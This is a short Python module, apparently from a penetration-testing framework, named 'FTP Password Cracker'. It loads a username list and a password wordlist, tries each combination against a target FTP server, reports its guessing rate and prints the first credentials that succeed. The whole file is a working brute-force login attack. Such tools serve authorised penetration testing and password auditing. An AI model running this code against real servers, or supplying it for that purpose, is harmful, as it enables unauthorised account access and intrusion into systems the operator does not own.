import ftplib
import sys
import time

from ...module import Opt, module
from .common import load_users, read_lines


@module(
    path="module/brute/ftp",
    name="FTP Password Cracker",
    description="Try FTP usernames and passwords from wordlists.",
    options=[
        Opt("RHOSTS", "Target host", required=True),
        Opt("RPORT", "FTP port", type="int", default="21"),
        Opt("USERNAME", "Single username; omit when using USERLIST", default=""),
        Opt("USERLIST", "File of usernames", type="path"),
        Opt("WORDLIST", "Password wordlist", required=True, type="path"),
        Opt("TIMEOUT", "Connection timeout in seconds", type="float", default="5"),
    ],
)
def run(opts):
    try:
        users = load_users(opts.get("USERNAME"), opts.get("USERLIST"))
        passwords = list(read_lines(opts["WORDLIST"]))
    except (OSError, ValueError) as exc:
        sys.stderr.write(f"[-] {exc}\n")
        return 2
    if not passwords:
        sys.stderr.write("[-] wordlist is empty\n")
        return 2

    print(f"[*] target  : {opts['RHOSTS']}:{opts['RPORT']}")
    print(f"[*] users   : {len(users)}")
    print(f"[*] passwords: {len(passwords)}")
    count = 0
    start = time.time()
    for user in users:
        for password in passwords:
            count += 1
            ftp = ftplib.FTP()
            try:
                ftp.connect(opts["RHOSTS"], opts["RPORT"], timeout=opts["TIMEOUT"])
                ftp.login(user, password)
                print(f"[+] login after {count} tries: {user}:{password}")
                return 0
            except ftplib.all_errors:
                pass
            finally:
                try:
                    ftp.close()
                except OSError:
                    pass
            if count % 200 == 0:
                rate = count / max(time.time() - start, 1e-6)
                sys.stderr.write(f"\r[*] {count} tried ({rate:,.0f}/s)")
                sys.stderr.flush()
    print(f"\n[-] no match after {count} tries")
    return 1
